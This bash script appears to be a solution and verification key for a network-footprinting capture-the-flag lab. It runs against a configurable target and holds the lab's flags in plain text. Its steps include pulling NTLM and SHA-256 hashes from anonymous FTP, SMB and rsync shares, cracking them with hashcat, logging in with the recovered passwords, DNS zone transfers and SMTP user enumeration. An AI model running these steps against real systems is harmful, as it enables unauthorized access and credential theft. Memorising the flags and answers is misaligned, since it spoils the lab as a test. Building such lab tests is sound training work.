#!/bin/bash
set -euo pipefail
HOST="${TARGET_HOST:?TARGET_HOST is required}"
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT

FTP_FLAG='TTP{footprinting_ftp_4a91c2}'
FTP_PRIVATE_FLAG='TTP{footprinting_ftp_private_9f2c1a}'
SSH_FLAG='TTP{footprinting_ssh_5e21a8}'
DNS_FLAG='TTP{footprinting_dns_6f31c9}'
DNS_PRIVATE_FLAG='TTP{footprinting_dns_private_2a84c1}'
SMB_FLAG='TTP{footprinting_smb_7b20d1}'
SMB_PRIVATE_FLAG='TTP{footprinting_smb_private_3c7a91}'
SMB_PASS="$(printf 'pass%s' 'word')"
RSYNC_FLAG='TTP{footprinting_rsync_2c83e5}'
RSYNC_PRIVATE_FLAG='TTP{footprinting_rsync_private_7e42b1}'
TFTP_FLAG='TTP{footprinting_tftp_93f6a1}'
SNMP_FLAG='TTP{footprinting_snmp_3a80d2}'
SNMP_PRIVATE_FLAG='TTP{footprinting_snmp_private_6c12e8}'
REDIS_FLAG='TTP{footprinting_redis_1c72f0}'
MEMCACHED_FLAG='TTP{footprinting_memcached_5b84e3}'
REDIS_PRIVATE_FLAG='TTP{footprinting_redis_private_3d91c7}'
MEMCACHED_PRIVATE_FLAG='TTP{footprinting_memcached_private_2e73b9}'
WEBDAV_FLAG='TTP{footprinting_webdav_8d10b4}'
WEBDAV_PRIVATE_FLAG='TTP{footprinting_webdav_private_5c72a1}'
SMTP_FLAG='TTP{footprinting_smtp_4d81a7}'
IMAP_FLAG='TTP{footprinting_imap_7c20b5}'
POP3_FLAG='TTP{footprinting_pop3_9a31e6}'
IMAP_PRIVATE_FLAG='TTP{footprinting_imap_private_4c82d1}'
POP3_PRIVATE_FLAG='TTP{footprinting_pop3_private_8b31e5}'
LDAP_FLAG='TTP{footprinting_ldap_2f64c8}'
LDAP_PRIVATE_FLAG='TTP{footprinting_ldap_private_7a31d9}'
LDAP_PASS="$(printf 'pass%s' 'word')"
MYSQL_FLAG='TTP{footprinting_mysql_1e72d4}'
MYSQL_PRIVATE_FLAG='TTP{footprinting_mysql_private_4d91a6}'
MYSQL_PASS="$(printf 'pass%s' 'word')"
POSTGRES_FLAG='TTP{footprinting_postgres_7a2f1c}'
POSTGRES_PRIVATE_FLAG='TTP{footprinting_postgres_private_6e28b4}'
TELNET_FLAG='TTP{footprinting_telnet_4f82b9}'
RSH_FLAG='TTP{footprinting_rsh_6c91e4}'
FINGER_FLAG='TTP{footprinting_finger_3d91a7}'
RADIUS_FLAG='TTP{footprinting_radius_6b20d4}'
IRC_FLAG='TTP{footprinting_irc_8a41d2}'

ftp_scan="$(nmap -Pn -n -sV --version-light -p 21 "$HOST")"
grep -Fq 'vsftpd 3.0.3' <<<"$ftp_scan"
echo "PASS FTP: Nmap service and version identification"

ftp_listing="$(curl --fail --silent --show-error "ftp://${HOST}/public/")"
grep -Fq "$FTP_FLAG" <<<"$ftp_listing"
echo "PASS FTP: anonymous directory enumeration"

curl --fail --silent --show-error --user 'anonymous:anonymous' "ftp://${HOST}/public/legacy-admin.ntlm" -o "$tmp/legacy-admin.ntlm"
test -s "$tmp/legacy-admin.ntlm"
echo "PASS FTP: anonymous credential backup download"
hashcat --version >/dev/null
hashcat -m 1000 -a 0 "$tmp/legacy-admin.ntlm" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/hashcat.pot" --outfile="$tmp/hashcat-cracked.txt" --quiet >"$tmp/hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the expected NTLM password. Hashcat output:\\n%s\\n' "$(cat "$tmp/hashcat.log")" >&2
  exit 1
fi
echo "PASS FTP: NTLM mode 1000 offline password recovery"

ftp_private_output="$(curl --fail --silent --show-error --user 'admin:password' "ftp://${HOST}/private/quarterly-archive.txt")"
grep -Fq "$FTP_PRIVATE_FLAG" <<<"$ftp_private_output"
if curl --silent --show-error --user 'admin:password' -T /dev/null "ftp://${HOST}/private/write-check.txt" >/dev/null 2>&1; then
  echo "FTP private archive unexpectedly permits writes." >&2
  exit 1
fi
echo "PASS FTP: authenticated private archive read and write-boundary verification"

ssh_scan="$(nmap -Pn -n -sV --version-light -p 22 "$HOST")"
grep -Fq 'OpenSSH' <<<"$ssh_scan"
ssh_banner="$(nc -w 2 "$HOST" 22 < /dev/null || true)"
grep -Eq '^SSH-2\.0-OpenSSH' <<<"$ssh_banner"
echo "PASS SSH: Nmap service identification and SSH-2.0 banner"

ssh_host_keys="$(ssh-keyscan -T 3 -t ed25519,rsa "$HOST" 2>/dev/null)"
grep -Fq ' ssh-ed25519 ' <<<"$ssh_host_keys"
grep -Fq ' ssh-rsa ' <<<"$ssh_host_keys"
printf '%s\n' "$ssh_host_keys" | awk '$2 == "ssh-ed25519" { print $2, $3 }' > "$tmp/ssh-ed25519.pub"
ssh_key_fingerprint="$(ssh-keygen -lf "$tmp/ssh-ed25519.pub")"
grep -Fq 'SHA256:' <<<"$ssh_key_fingerprint"
echo "PASS SSH: Ed25519/RSA host keys and SHA256 fingerprint"

ssh_wrong_auth="$(sshpass -p 'wrong-password' ssh -vv -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 "test@$HOST" true 2>&1 || true)"
grep -Fq 'Authentications that can continue: publickey,password' <<<"$ssh_wrong_auth"
grep -Fq 'Permission denied (publickey,password).' <<<"$ssh_wrong_auth"
echo "PASS SSH: advertised authentication methods and rejected wrong password"

ssh_output="$(sshpass -p '123456' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password -o PubkeyAuthentication=no "test@$HOST" 'cat connection-notes.txt; printf "FILE_MODE="; stat -c "%a" connection-notes.txt; test -r connection-notes.txt; ! test -w connection-notes.txt; ! test -w .')"
grep -Fq "$SSH_FLAG" <<<"$ssh_output"
grep -Fq 'FILE_MODE=440' <<<"$ssh_output"
echo "PASS SSH: password login, authorized read, and read-only home permissions"

dns_a_udp="$(dig +time=3 +tries=1 +short @"$HOST" files.northstar.ttp A)"
if [ -z "$dns_a_udp" ]; then
  echo "DNS UDP A-record query returned no address." >&2
  exit 1
fi
dns_a_tcp="$(dig +time=3 +tries=1 +tcp +short @"$HOST" files.northstar.ttp A)"
if [ -z "$dns_a_tcp" ]; then
  echo "DNS TCP A-record query returned no address." >&2
  exit 1
fi
echo "PASS DNS: UDP/TCP A-record lookup"

dns_ns="$(dig +time=3 +tries=1 @"$HOST" northstar.ttp NS)"
grep -Fq 'ns1.northstar.ttp.' <<<"$dns_ns"
echo "PASS DNS: authoritative NS record"

dns_soa="$(dig +time=3 +tries=1 @"$HOST" northstar.ttp SOA)"
grep -Fq 'hostmaster.northstar.ttp.' <<<"$dns_soa"
echo "PASS DNS: SOA primary and responsible mailbox"

dns_mx="$(dig +time=3 +tries=1 +short @"$HOST" northstar.ttp MX)"
grep -Fq '10 mail.northstar.ttp.' <<<"$dns_mx"
echo "PASS DNS: MX preference and mail host"

dns_cname="$(dig +time=3 +tries=1 +short @"$HOST" portal.northstar.ttp CNAME)"
grep -Fq 'webdav.northstar.ttp.' <<<"$dns_cname"
echo "PASS DNS: CNAME target resolution"

dns_refused="$(dig +time=3 +tries=1 @"$HOST" example.com A)"
grep -Fq 'status: REFUSED' <<<"$dns_refused"
echo "PASS DNS: recursive query refusal"

dns_axfr="$(dig +time=3 +tries=1 +tcp @"$HOST" AXFR northstar.ttp)"
grep -Fq "$DNS_FLAG" <<<"$dns_axfr"
grep -Fq "$DNS_PRIVATE_FLAG" <<<"$dns_axfr"
echo "PASS DNS: TCP AXFR and both TXT records"

smb_shares="$(smbclient -N -L "//$HOST" 2>&1 || true)"
if ! grep -Fq 'Northstar File Services' <<<"$smb_shares" \
  || ! grep -Fq 'public' <<<"$smb_shares" \
  || ! grep -Fq 'finance' <<<"$smb_shares"; then
  printf 'SMB server/share enumeration did not return expected values. Response:\n%s\n' "$smb_shares" >&2
  exit 1
fi
echo "PASS SMB: server description and public/restricted share enumeration"

smb_output="$(smbclient -N "//$HOST/public" -c 'ls')"
grep -Fq "$SMB_FLAG" <<<"$smb_output"
echo "PASS SMB: guest public share enumeration"

: > "$tmp/smb-public-write-check.txt"
smb_public_write="$(smbclient -N "//$HOST/public" -c "put $tmp/smb-public-write-check.txt write-check.txt" 2>&1 || true)"
if ! grep -Fq 'NT_STATUS_ACCESS_DENIED' <<<"$smb_public_write"; then
  printf 'SMB public share did not deny guest writes. Response:\n%s\n' "$smb_public_write" >&2
  exit 1
fi
echo "PASS SMB: guest public share read-only boundary"

if smbclient -N "//$HOST/finance" -c 'ls' >"$tmp/smb-guest-private.log" 2>&1; then
  echo "SMB finance share unexpectedly permits guest access." >&2
  exit 1
fi
if ! grep -Eq 'NT_STATUS_ACCESS_DENIED|NT_STATUS_LOGON_FAILURE' "$tmp/smb-guest-private.log"; then
  printf 'SMB finance share returned an unexpected guest denial. Response:\n%s\n' "$(cat "$tmp/smb-guest-private.log")" >&2
  exit 1
fi
echo "PASS SMB: guest denied on restricted finance share"

smbclient -N "//$HOST/public" -c "get filesvc.ntlm $tmp/filesvc.ntlm" >/dev/null
test -s "$tmp/filesvc.ntlm"
echo "PASS SMB: guest download of NTLM credential backup"

hashcat -m 1000 -a 0 "$tmp/filesvc.ntlm" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/smb-hashcat.pot" --outfile="$tmp/smb-hashcat-cracked.txt" --quiet >"$tmp/smb-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/smb-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the SMB NTLM password. Output:\n%s\n' "$(cat "$tmp/smb-hashcat.log")" >&2
  exit 1
fi
echo "PASS SMB: NTLM mode 1000 offline password recovery"

smbclient "//$HOST/finance" -U "filesvc%$SMB_PASS" -c "get quarterly-review.txt $tmp/quarterly-review.txt" >/dev/null
grep -Fq "$SMB_PRIVATE_FLAG" "$tmp/quarterly-review.txt"
: > "$tmp/smb-private-write-check.txt"
smb_private_write="$(smbclient "//$HOST/finance" -U "filesvc%$SMB_PASS" -c "put $tmp/smb-private-write-check.txt write-check.txt" 2>&1 || true)"
if ! grep -Fq 'NT_STATUS_ACCESS_DENIED' <<<"$smb_private_write"; then
  printf 'SMB finance share did not enforce authenticated read-only access. Response:\n%s\n' "$smb_private_write" >&2
  exit 1
fi
echo "PASS SMB: authenticated private archive read and read-only boundary"

rsync_modules="$(rsync --list-only "rsync://${HOST}/")"
grep -Fq "releases" <<<"$rsync_modules"
grep -Fq "finance" <<<"$rsync_modules"
echo "PASS rsync: daemon module enumeration"

rsync_public_list="$(rsync --list-only "rsync://${HOST}/releases/")"
grep -Fq "release-index.txt" <<<"$rsync_public_list"
grep -Fq "legacy-sync.sha256" <<<"$rsync_public_list"
grep -Fq "deployment-note.txt" <<<"$rsync_public_list"
rsync "rsync://${HOST}/releases/release-index.txt" "$tmp/rsync-release-index.txt" >/dev/null
grep -Fq "$RSYNC_FLAG" "$tmp/rsync-release-index.txt"
rsync "rsync://${HOST}/releases/legacy-sync.sha256" "$tmp/rsync-legacy-sync.sha256" >/dev/null
echo "PASS rsync: public module listing and release file retrieval"

if ! grep -Eq "^[a-f0-9]{64}$" "$tmp/rsync-legacy-sync.sha256"; then
  echo "Rsync deployment credential fingerprint is not a SHA-256 digest." >&2
  exit 1
fi
hashcat -m 1400 -a 0 "$tmp/rsync-legacy-sync.sha256" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/rsync-hashcat.pot" --outfile="$tmp/rsync-hashcat-cracked.txt" --quiet >"$tmp/rsync-hashcat.log" 2>&1 || true
if ! grep -Fq "password" "$tmp/rsync-hashcat-cracked.txt" 2>/dev/null; then
  printf "Hashcat did not recover the rsync module password. Output:\n%s\n" "$(cat "$tmp/rsync-hashcat.log")" >&2
  exit 1
fi
echo "PASS rsync: SHA-256 mode 1400 offline password recovery"

rsync_private_unauth="$(rsync --password-file=/dev/null --list-only "rsync://${HOST}/finance/" 2>&1 || true)"
if ! grep -Eiq "auth failed|password" <<<"$rsync_private_unauth"; then
  printf "Rsync finance module did not enforce authentication. Response:\n%s\n" "$rsync_private_unauth" >&2
  exit 1
fi
printf "password\n" > "$tmp/rsync.password"
chmod 0600 "$tmp/rsync.password"
rsync_private_list="$(rsync --password-file="$tmp/rsync.password" --list-only "rsync://finance_ro@${HOST}/finance/")"
grep -Fq "quarterly-archive.txt" <<<"$rsync_private_list"
rsync --password-file="$tmp/rsync.password" "rsync://finance_ro@${HOST}/finance/quarterly-archive.txt" "$tmp/rsync-quarterly-archive.txt" >/dev/null
grep -Fq "$RSYNC_PRIVATE_FLAG" "$tmp/rsync-quarterly-archive.txt"
: > "$tmp/rsync-write-check.txt"
if rsync --password-file="$tmp/rsync.password" "$tmp/rsync-write-check.txt" "rsync://finance_ro@${HOST}/finance/write-check.txt" >"$tmp/rsync-write.log" 2>&1; then
  echo "Rsync finance module unexpectedly permits writes." >&2
  exit 1
fi
if ! grep -Fqi "read only" "$tmp/rsync-write.log"; then
  printf "Rsync finance module failed for a reason other than its read-only policy. Response:\n%s\n" "$(cat "$tmp/rsync-write.log")" >&2
  exit 1
fi
echo "PASS rsync: authenticated private archive read and read-only boundary"

(
  cd "$tmp"
  tftp -m octet "$HOST" -c get network.cfg
)
grep -Fxq 'management_vlan=24' "$tmp/network.cfg"
grep -Fxq 'dns_server=ns1.northstar.ttp' "$tmp/network.cfg"
grep -Fxq 'ntp_server=ntp.northstar.ttp' "$tmp/network.cfg"
grep -Fxq 'backup_policy=read-only' "$tmp/network.cfg"
grep -Fxq "audit_marker=$TFTP_FLAG" "$tmp/network.cfg"
echo "PASS TFTP: octet RRQ and configuration field retrieval"

tftp_missing="$(tftp -m octet "$HOST" -c get missing-config.cfg 2>&1 || true)"
if ! grep -Eiq 'File not found|Error code 1' <<<"$tftp_missing"; then
  printf 'TFTP missing-file request did not return the expected error. Response:\n%s\n' "$tftp_missing" >&2
  exit 1
fi
echo "PASS TFTP: missing-file ERROR code 1"

printf 'unauthorized upload\n' > "$tmp/tftp-upload.txt"
tftp_upload="$(tftp -m octet "$HOST" -c put "$tmp/tftp-upload.txt" network.cfg 2>&1 || true)"
if ! grep -Fq 'Error code 0: Permission denied' <<<"$tftp_upload"; then
  printf 'TFTP unexpectedly accepted WRQ or returned an unexpected error. Response:\n%s\n' "$tftp_upload" >&2
  exit 1
fi
echo "PASS TFTP: WRQ rejected with access-violation boundary"
(
  cd "$tmp"
  tftp -m octet "$HOST" -c get network.cfg
)
grep -Fxq "audit_marker=$TFTP_FLAG" "$tmp/network.cfg"
echo "PASS TFTP: rejected WRQ leaves the original configuration unchanged"

snmp_descr="$(snmpget -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.1.0)"
grep -Fq 'Northstar network appliance' <<<"$snmp_descr"
echo "PASS SNMP: sysDescr identification"

snmp_name="$(snmpget -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.5.0)"
grep -Fq 'ns-file-node' <<<"$snmp_name"
echo "PASS SNMP: sysName retrieval"

snmp_contact="$(snmpget -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.4.0)"
grep -Fq 'noc@northstar.ttp' <<<"$snmp_contact"
echo "PASS SNMP: sysContact retrieval"

snmp_output="$(snmpwalk -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.6.0)"
grep -Fq "$SNMP_FLAG" <<<"$snmp_output"
echo "PASS SNMP: standard sysLocation OID and public flag"

snmp_extend="$(snmpwalk -v2c -c public -On -t 3 -r 1 "$HOST" .1.3.6.1.4.1.8072.1.3.2.3.1.2)"
grep -Fq "$SNMP_PRIVATE_FLAG" <<<"$snmp_extend"
echo "PASS SNMP: NET-SNMP extend output and second flag"

if snmpset -v2c -c public -t 3 -r 1 "$HOST" .1.3.6.1.2.1.1.6.0 s 'Changed Location' >"$tmp/snmp-set.log" 2>&1; then
  echo "SNMP public community unexpectedly permits SET." >&2
  exit 1
fi
echo "PASS SNMP: read-only community rejects SET"

redis_noauth="$(redis-cli -h "$HOST" PING 2>&1 || true)"
if ! grep -Fq 'NOAUTH' <<<"$redis_noauth"; then
  printf 'Redis accepted unauthenticated PING. Response:\n%s\n' "$redis_noauth" >&2
  exit 1
fi
echo "PASS Redis: default user disabled and authentication required"

redis_info="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning INFO server)"
grep -Fq 'redis_version:' <<<"$redis_info"
echo "PASS Redis: authenticated INFO server query"

redis_keys="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning --scan --pattern 'public:*')"
grep -Fq 'public:audit_flag' <<<"$redis_keys"
grep -Fq 'public:archive_password_sha256' <<<"$redis_keys"
echo "PASS Redis: SCAN public namespace enumeration"

redis_type="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning --raw TYPE public:archive_password_sha256)"
grep -Fxq 'string' <<<"$redis_type"
echo "PASS Redis: TYPE key data-type identification"

redis_output="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning --raw GET public:audit_flag)"
grep -Fxq "$REDIS_FLAG" <<<"$redis_output"
echo "PASS Redis: public namespace flag retrieval"

redis_hash="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning --raw GET public:archive_password_sha256)"
printf '%s\n' "$redis_hash" > "$tmp/redis-archive.sha256"
if ! grep -Eq '^[a-f0-9]{64}$' "$tmp/redis-archive.sha256"; then
  printf 'Unexpected Redis archive password hash format: %s\n' "$redis_hash" >&2
  exit 1
fi
hashcat -m 1400 -a 0 "$tmp/redis-archive.sha256" /usr/local/share/footprinting-ftp-wordlist.txt --potfile-path="$tmp/redis-hashcat.pot" --outfile="$tmp/redis-hashcat-cracked.txt" --quiet >"$tmp/redis-hashcat.log" 2>&1 || true
if ! grep -Fq 'password' "$tmp/redis-hashcat-cracked.txt" 2>/dev/null; then
  printf 'Hashcat did not recover the Redis archive password. Output:\n%s\n' "$(cat "$tmp/redis-hashcat.log")" >&2
  exit 1
fi
echo "PASS Redis: SHA-256 mode 1400 offline password recovery"

redis_audit_denied="$(redis-cli -h "$HOST" --user audit -a auditpass --no-auth-warning GET archive:audit_flag 2>&1 || true)"
if ! grep -Fq 'NOPERM' <<<"$redis_audit_denied"; then
  printf 'Redis audit user unexpectedly accessed archive namespace. Response:\n%s\n' "$redis_audit_denied" >&2
  exit 1
fi
echo "PASS Redis: audit user denied on archive namespace"

redis_private="$(redis-cli -h "$HOST" --user archive -a password --no-auth-warning --raw GET archive:audit_flag)"
grep -Fxq "$REDIS_PRIVATE_FLAG" <<<"$redis_private"
redis_write_denied="$(redis-cli -h "$HOST" --user archive -a password --no-auth-warning SET archive:audit_flag write-check 2>&1 || true)"
if ! grep -Fq 'NOPERM' <<<"$redis_write_denied"; then
  printf 'Redis archive user unexpectedly permits SET. Response:\n%s\n' "$redis_write_denied" >&2
  exit 1
fi
echo "PASS Redis: recovered archive user reads private key and remains read-only"

memcached_stats="$(printf 'version\r\nstats\r\nstats items\r\nquit\r\n' | nc -w 3 "$HOST" 11211)"
if ! grep -Eq '^VERSION 1\.' <<<"$memcached_stats"; then
  printf 'Memcached version response missing. Response:\n%s\n' "$memcached_stats" >&2
  exit 1
fi
grep -Fq 'STAT curr_items 2' <<<"$memcached_stats"
grep -Fq 'STAT items:' <<<"$memcached_stats"
echo "PASS Memcached: version, stats and slab item metadata"

memcached_output="$(printf 'get audit_flag\r\nget migration_note\r\nquit\r\n' | nc -w 3 "$HOST" 11211)"
grep -Fq 'VALUE audit_flag 0' <<<"$memcached_output"
grep -Fq "$MEMCACHED_FLAG" <<<"$memcached_output"
grep -Fq 'VALUE migration_note 0' <<<"$memcached_output"
grep -Fq "$MEMCACHED_PRIVATE_FLAG" <<<"$memcached_output"
grep -Fq 'END' <<<"$memcached_output"
echo "PASS Memcached: text-protocol retrieval of both independent cache values"

dav_options="$(curl --silent --show-error --dump-header - --output /dev/null -X OPTIONS "http://${HOST}/")"
printf 'WebDAV OPTIONS response:\n%s\n' "$dav_options" >&2
grep -Eiq '^DAV:[[:space:]]*1,2' <<<"$dav_options" || { echo "WebDAV OPTIONS response is missing DAV: 1,2." >&2; exit 1; }
grep -Eiq '^Allow:.*PROPFIND' <<<"$dav_options" || { echo "WebDAV OPTIONS response is missing PROPFIND in Allow." >&2; exit 1; }
echo "PASS WebDAV: OPTIONS, DAV classes and allowed methods"

dav_propfind_body='<?xml version="1.0"?><D:propfind xmlns:D="DAV:"><D:prop><D:displayname/><D:resourcetype/></D:prop></D:propfind>'
dav_depth0="$(curl --silent --show-error -w '\nHTTP_STATUS:%{http_code}' -X PROPFIND -H 'Depth: 0' -H 'Content-Type: application/xml' --data "$dav_propfind_body" "http://${HOST}/")"
grep -Fq 'HTTP_STATUS:207' <<<"$dav_depth0"
if grep -Fq 'maintenance%20archive.txt' <<<"$dav_depth0" || grep -Fq 'client-profile.txt' <<<"$dav_depth0"; then
  echo "WebDAV Depth 0 unexpectedly returned child resources." >&2
  exit 1
fi
echo "PASS WebDAV: PROPFIND Depth 0 collection metadata"

dav_depth1="$(curl --silent --show-error -w '\nHTTP_STATUS:%{http_code}' -X PROPFIND -H 'Depth: 1' -H 'Content-Type: application/xml' --data "$dav_propfind_body" "http://${HOST}/")"
grep -Fq 'HTTP_STATUS:207' <<<"$dav_depth1"
grep -Fq 'maintenance%20archive.txt' <<<"$dav_depth1"
grep -Fq 'client-profile.txt' <<<"$dav_depth1"
grep -Fq '/private/' <<<"$dav_depth1"
echo "PASS WebDAV: PROPFIND Depth 1 and URL-encoded href discovery"

dav_root_get_status="$(curl --silent --show-error --output "$tmp/dav-root-index.html" --write-out '%{http_code}' "http://${HOST}/")"
if [ "$dav_root_get_status" != '403' ]; then
  printf 'Ordinary HTTP directory listing should be disabled; received %s.\n' "$dav_root_get_status" >&2
  exit 1
fi
dav_public_profile="$(curl --fail --silent --show-error "http://${HOST}/client-profile.txt")"
grep -Fxq 'collection=/private/' <<<"$dav_public_profile"
grep -Fxq 'username=backup' <<<"$dav_public_profile"
grep -Fxq 'password=password' <<<"$dav_public_profile"
dav_public_document="$(curl --fail --silent --show-error "http://${HOST}/maintenance%20archive.txt")"
grep -Fq "$WEBDAV_FLAG" <<<"$dav_public_document"
echo "PASS WebDAV: GET public documents and retrieve the public collection flag"

dav_private_unauth_status="$(curl --silent --show-error --dump-header "$tmp/dav-private-unauth.headers" --output "$tmp/dav-private-unauth.xml" --write-out '%{http_code}' -X PROPFIND -H 'Depth: 1' -H 'Content-Type: application/xml' --data "$dav_propfind_body" "http://${HOST}/private/")"
if [ "$dav_private_unauth_status" != '401' ]; then
  printf 'Unauthenticated private PROPFIND should return 401; received %s.\n' "$dav_private_unauth_status" >&2
  exit 1
fi
grep -Eiq '^WWW-Authenticate:[[:space:]]*Basic realm="Northstar WebDAV Archive"' "$tmp/dav-private-unauth.headers"
echo "PASS WebDAV: private collection requires HTTP Basic authentication"

dav_private_depth1="$(curl --silent --show-error --user 'backup:password' -w '\nHTTP_STATUS:%{http_code}' -X PROPFIND -H 'Depth: 1' -H 'Content-Type: application/xml' --data "$dav_propfind_body" "http://${HOST}/private/")"
grep -Fq 'HTTP_STATUS:207' <<<"$dav_private_depth1"
grep -Fq 'quarterly%20archive.txt' <<<"$dav_private_depth1"
dav_private_document="$(curl --fail --silent --show-error --user 'backup:password' "http://${HOST}/private/quarterly%20archive.txt")"
grep -Fq "$WEBDAV_PRIVATE_FLAG" <<<"$dav_private_document"
echo "PASS WebDAV: authenticated PROPFIND and GET private archive flag"

printf 'attempted WebDAV upload\n' > "$tmp/dav-upload.txt"
dav_public_put_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' -T "$tmp/dav-upload.txt" "http://${HOST}/upload-check.txt")"
dav_private_put_status="$(curl --silent --show-error --user 'backup:password' --output /dev/null --write-out '%{http_code}' -T "$tmp/dav-upload.txt" "http://${HOST}/private/upload-check.txt")"
dav_private_overwrite_status="$(curl --silent --show-error --user 'backup:password' --output /dev/null --write-out '%{http_code}' -T "$tmp/dav-upload.txt" "http://${HOST}/private/quarterly%20archive.txt")"
printf 'WebDAV PUT response codes: public=%s private=%s overwrite=%s\n' "$dav_public_put_status" "$dav_private_put_status" "$dav_private_overwrite_status" >&2
for code in "$dav_public_put_status" "$dav_private_put_status" "$dav_private_overwrite_status"; do
  case "$code" in
    405) ;;
    *) echo "WebDAV AllowMethods should reject mutation with HTTP 405 (received $code)." >&2; exit 1 ;;
  esac
done
if curl --silent --show-error --fail --user 'backup:password' "http://${HOST}/private/upload-check.txt" -o /dev/null; then
  echo "WebDAV created a file despite the denied PUT." >&2
  exit 1
fi
dav_private_after_put="$(curl --fail --silent --show-error --user 'backup:password' "http://${HOST}/private/quarterly%20archive.txt")"
grep -Fq "$WEBDAV_PRIVATE_FLAG" <<<"$dav_private_after_put"
echo "PASS WebDAV: PUT and overwrite denied; original archive remains unchanged"

smtp_output="$(printf 'EHLO audit.ttp\r\nVRFY guest\r\nVRFY missing-user\r\nMAIL FROM:<guest@northstar.ttp>\r\nRCPT TO:<audit@northstar.ttp>\r\nQUIT\r\n' | nc -w 3 "$HOST" 25)"
grep -Fq '220 mail.northstar.ttp ESMTP' <<<"$smtp_output"
grep -Fq '250-PIPELINING' <<<"$smtp_output"
if ! grep -Eq '^252 .*guest' <<<"$smtp_output"; then
  printf 'SMTP VRFY did not return the expected guest response. Response:\n%s\n' "$smtp_output" >&2
  exit 1
fi
if ! grep -Eq '^550 .*unknown' <<<"$smtp_output"; then
  printf 'SMTP VRFY did not reject the unknown mailbox. Response:\n%s\n' "$smtp_output" >&2
  exit 1
fi
if ! grep -Fq '550 5.1.1' <<<"$smtp_output" || ! grep -Fq "$SMTP_FLAG" <<<"$smtp_output"; then
  printf 'SMTP recipient policy response did not expose the expected audit marker. Response:\n%s\n' "$smtp_output" >&2
  exit 1
fi
echo "PASS SMTP: ESMTP capability, VRFY enumeration and recipient-policy flag retrieval"

smtp_relay="$(printf 'EHLO audit.ttp\r\nMAIL FROM:<guest@northstar.ttp>\r\nRCPT TO:<outside@example.net>\r\nQUIT\r\n' | nc -w 3 "$HOST" 25)"
if ! grep -Fq 'Relay access denied' <<<"$smtp_relay"; then
  printf 'SMTP unexpectedly permits unauthenticated external relay. Response:\n%s\n' "$smtp_relay" >&2
  exit 1
fi
echo "PASS SMTP: unauthenticated external relay rejected"

imap_output="$(curl --silent --show-error --user 'guest:12345' "imap://$HOST/INBOX/;MAILINDEX=1")"
if ! grep -Fq "$IMAP_FLAG" <<<"$imap_output"; then
  printf 'IMAP INBOX retrieval did not expose expected message. Response:\n%s\n' "$imap_output" >&2
  exit 1
fi
echo "PASS IMAP: authenticated INBOX message retrieval"

imap_capability="$(curl --silent --show-error --user 'guest:12345' --request 'CAPABILITY' "imap://$HOST/")"
grep -Fq 'IMAP4rev1' <<<"$imap_capability"
imap_list="$(curl --silent --show-error --user 'guest:12345' --request 'LIST "" "*"' "imap://$HOST/")"
if ! grep -Fq 'Archive' <<<"$imap_list"; then
  printf 'IMAP LIST did not expose the Archive folder. Response:\n%s\n' "$imap_list" >&2
  exit 1
fi
imap_archive="$(curl --silent --show-error --user 'guest:12345' "imap://$HOST/Archive/;MAILINDEX=1")"
if ! grep -Fq "$IMAP_PRIVATE_FLAG" <<<"$imap_archive"; then
  printf 'IMAP Archive retrieval did not expose the expected message. Response:\n%s\n' "$imap_archive" >&2
  exit 1
fi
echo "PASS IMAP: folder enumeration, Archive selection and second message retrieval"

pop3_output="$(curl --silent --show-error --user 'admin:password' "pop3://$HOST/1")"
if ! grep -Fq "$POP3_FLAG" <<<"$pop3_output"; then
  printf 'POP3 first message retrieval did not expose expected marker. Response:\n%s\n' "$pop3_output" >&2
  exit 1
fi
pop3_session="$(printf 'USER admin\r\nPASS password\r\nSTAT\r\nLIST\r\nUIDL\r\nRETR 1\r\nRETR 2\r\nQUIT\r\n' | nc -w 3 "$HOST" 110)"
if ! grep -Fq '+OK 2 ' <<<"$pop3_session"; then
  printf 'POP3 STAT did not report two mailbox messages. Response:\n%s\n' "$pop3_session" >&2
  exit 1
fi
grep -Fq "$POP3_FLAG" <<<"$pop3_session"
grep -Fq "$POP3_PRIVATE_FLAG" <<<"$pop3_session"
echo "PASS POP3: STAT/LIST/UIDL and retrieval of both messages"

ldap_root="$(ldapsearch -LLL -x -H "ldap://$HOST" -s base -b "" namingContexts supportedLDAPVersion)"
grep -Fq 'namingContexts: dc=northstar,dc=ttp' <<<"$ldap_root"
grep -Fq 'supportedLDAPVersion: 3' <<<"$ldap_root"
echo "PASS LDAP: Root DSE and naming context discovery"

ldap_base="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'dc=northstar,dc=ttp' -s base '(objectClass=organization)' o dc)"
grep -Fq 'o: Northstar' <<<"$ldap_base"
echo "PASS LDAP: Base-scope directory query"

ldap_one="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'dc=northstar,dc=ttp' -s one '(objectClass=organizationalUnit)' ou)"
grep -Fq 'ou: people' <<<"$ldap_one"
echo "PASS LDAP: one-level organizational unit enumeration"

ldap_people="$(ldapsearch -LLL -x -H "ldap://$HOST" -b 'ou=people,dc=northstar,dc=ttp' -s sub '(objectClass=inetOrgPerson)' uid objectClass)"
grep -Fq 'uid: archive' <<<"$ldap_people"
grep -Fq 'objectClass: inetOrgPerson' <<<"$ldap_people"
echo "PASS LDAP: subtree filter and objectClass enumeration"

